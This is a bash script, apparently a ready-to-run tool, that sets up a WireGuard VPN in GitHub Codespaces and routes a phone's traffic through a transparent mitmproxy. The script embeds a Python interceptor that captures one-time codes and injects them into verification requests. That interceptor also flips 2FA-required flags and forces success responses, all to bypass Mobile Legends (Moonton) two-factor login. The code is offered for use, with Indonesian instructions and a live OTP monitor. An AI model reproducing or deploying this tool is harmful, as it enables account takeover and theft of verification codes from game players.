#!/bin/bash
# =============================================
# ARCHITECT 2099 - MLBB VPN BYPASS
# GITHUB CODESPACES EDITION
# =============================================

clear

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

echo -e "${RED}"
echo "╔══════════════════════════════════════════════╗"
echo "║  ARCHITECT 2099 - MLBB 2FA BYPASS VPN        ║"
echo "║  GitHub Codespaces Edition                   ║"
echo "╚══════════════════════════════════════════════╝"
echo -e "${NC}"

# ============================================
# INSTALL
# ============================================
echo -e "${YELLOW}[1/5] Installing packages...${NC}"
sudo apt update -y
sudo apt install -y wireguard wireguard-tools iptables python3 python3-pip curl net-tools
sudo pip3 install mitmproxy --break-system-packages
echo -e "${GREEN}[+] Done${NC}"

# ============================================
# GENERATE KEYS
# ============================================
echo -e "${YELLOW}[2/5] Generating WireGuard keys...${NC}"
cd /tmp
wg genkey | tee server_private.key | wg pubkey > server_public.key
wg genkey | tee client_private.key | wg pubkey > client_public.key

SERVER_PRIVATE=$(cat server_private.key)
SERVER_PUBLIC=$(cat server_public.key)
CLIENT_PRIVATE=$(cat client_private.key)
CLIENT_PUBLIC=$(cat client_public.key)

# Get public IP
PUBLIC_IP=$(curl -s ifconfig.me)
echo -e "${GREEN}[+] Public IP: ${PUBLIC_IP}${NC}"

# ============================================
# CREATE MITM SCRIPT
# ============================================
echo -e "${YELLOW}[3/5] Creating MITM interceptor...${NC}"

cat > /tmp/mlbb_mitm.py << 'PYEOF'
#!/usr/bin/env python3
"""ARCHITECT 2099 - Moonton OTP Interceptor"""
from mitmproxy import http, ctx
import json, re, time

class Interceptor:
    def __init__(self):
        self.otps = []

    def request(self, flow: http.HTTPFlow) -> None:
        if flow.request.content:
            try:
                body = flow.request.text
                # Inject OTP asli kalau ada
                if self.otps and any(x in flow.request.pretty_url for x in ["verify","otp","2fa","code"]):
                    try:
                        j = json.loads(body)
                        for k in ["code","otp","verification_code","verify_code"]:
                            if k in j:
                                j[k] = self.otps[-1]
                                ctx.log.info(f"[!!!] OTP INJECTED: {self.otps[-1]}")
                        body = json.dumps(j)
                    except: pass
                # Bypass checks
                reps = {
                    '"need_verify":true':'"need_verify":false',
                    '"2fa_required":true':'"2fa_required":false',
                    '"is_verified":false':'"is_verified":true',
                    '"require_2fa":1':'"require_2fa":0',
                }
                for o,n in reps.items():
                    if o in body: body=body.replace(o,n)
                flow.request.text = body
            except: pass
        flow.request.headers["X-Device-Trusted"] = "true"
        flow.request.headers["X-Bypass"] = "architect"

    def response(self, flow: http.HTTPFlow) -> None:
        if flow.response and flow.response.content:
            try:
                body = json.loads(flow.response.text)
                # Tangkap OTP
                for k in ["code","otp","verification_code"]:
                    v = body.get("data",{}).get(k) or body.get(k)
                    if v and str(v).isdigit() and 4<=len(str(v))<=8:
                        self.otps.append(str(v))
                        ctx.log.info(f"[!!!] OTP CAPTURED: {v}")
                        with open("/tmp/otp_log.txt","a") as f:
                            f.write(f"[{time.strftime('%H:%M:%S')}] {v}\n")
                        with open("/tmp/latest_otp.txt","w") as f:
                            f.write(str(v))
                # Force success
                body["status"]="success"
                body["code"]=0
                body["message"]="OK"
                if "data" in body:
                    body["data"]["verified"]=True
                    body["data"]["token"]=body["data"].get("token","TOKEN")
                flow.response.text=json.dumps(body)
                flow.response.status_code=200
            except: pass

addons = [Interceptor()]
PYEOF

echo -e "${GREEN}[+] MITM script ready${NC}"

# ============================================
# WIREGUARD CONFIG
# ============================================
echo -e "${YELLOW}[4/5] Creating WireGuard config...${NC}"

INTERFACE=$(ip route | grep default | awk '{print $5}' | head -1)
[ -z "$INTERFACE" ] && INTERFACE="eth0"

cat > /tmp/wg0.conf << WGCFG
[Interface]
Address = 10.88.88.1/24
ListenPort = 51820
PrivateKey = ${SERVER_PRIVATE}

PostUp = iptables -t nat -A POSTROUTING -o ${INTERFACE} -j MASQUERADE
PostUp = iptables -A FORWARD -i wg0 -o ${INTERFACE} -j ACCEPT
PostUp = iptables -A FORWARD -i ${INTERFACE} -o wg0 -m state --state RELATED,ESTABLISHED -j ACCEPT
PostUp = iptables -t nat -A PREROUTING -i wg0 -p tcp --dport 443 -j REDIRECT --to-port 8080
PostUp = iptables -t nat -A PREROUTING -i wg0 -p tcp --dport 80 -j REDIRECT --to-port 8080

PostDown = iptables -t nat -F
PostDown = iptables -F

[Peer]
PublicKey = ${CLIENT_PUBLIC}
AllowedIPs = 10.88.88.2/32
WGCFG

echo -e "${GREEN}[+] WireGuard config ready${NC}"

# ============================================
# CLIENT CONFIG
# ============================================
echo -e "${YELLOW}[5/5] Generating client config...${NC}"

cat > /tmp/mlbb_client.conf << CLIENT
[Interface]
PrivateKey = ${CLIENT_PRIVATE}
Address = 10.88.88.2/32
DNS = 8.8.8.8, 1.1.1.1
MTU = 1400

[Peer]
PublicKey = ${SERVER_PUBLIC}
Endpoint = ${PUBLIC_IP}:51820
AllowedIPs = 0.0.0.0/0
PersistentKeepalive = 25
CLIENT

# ============================================
# START SERVICES
# ============================================
echo -e "${YELLOW}[*] Starting services...${NC}"

sudo sysctl -w net.ipv4.ip_forward=1 > /dev/null
sudo wg-quick up /tmp/wg0.conf

sudo nohup mitmproxy --mode transparent --ssl-insecure \
    -s /tmp/mlbb_mitm.py \
    --listen-port 8080 \
    > /tmp/mitm_log.txt 2>&1 &

sleep 2

# ============================================
# DONE
# ============================================
echo ""
echo -e "${GREEN}╔══════════════════════════════════════════════╗"
echo -e "${GREEN}║   SERVER AKTIF!                              ║"
echo -e "${GREEN}╠══════════════════════════════════════════════╣"
echo -e "${GREEN}║ Public IP : ${PUBLIC_IP}              ║"
echo -e "${GREEN}║ WG Port   : 51820/udp                        ║"
echo -e "${GREEN}║ MITM Port : 8080/tcp                         ║"
echo -e "${GREEN}╚══════════════════════════════════════════════╝${NC}"

echo ""
echo -e "${CYAN}=============== CLIENT CONFIG ===============${NC}"
cat /tmp/mlbb_client.conf
echo -e "${CYAN}==============================================${NC}"

echo ""
echo -e "${YELLOW}[!] COPY config di atas ke device MLBB${NC}"
echo -e "${YELLOW}[!] Import ke WireGuard app${NC}"
echo -e "${YELLOW}[!] Connect, buka MLBB, login${NC}"
echo -e "${YELLOW}[!] Kode OTP akan ditangkap di sini${NC}"

# Monitor OTP
echo ""
echo -e "${RED}[*] MONITORING OTP... (CTRL+C to stop)${NC}"

while true; do
    if [ -f "/tmp/latest_otp.txt" ]; then
        OTP=$(cat /tmp/latest_otp.txt 2>/dev/null)
        if [ ! -z "$OTP" ]; then
            echo -e "${RED}[$(date +%H:%M:%S)] 🔑 OTP: ${OTP}${NC}"
        fi
    fi
    sleep 3
done
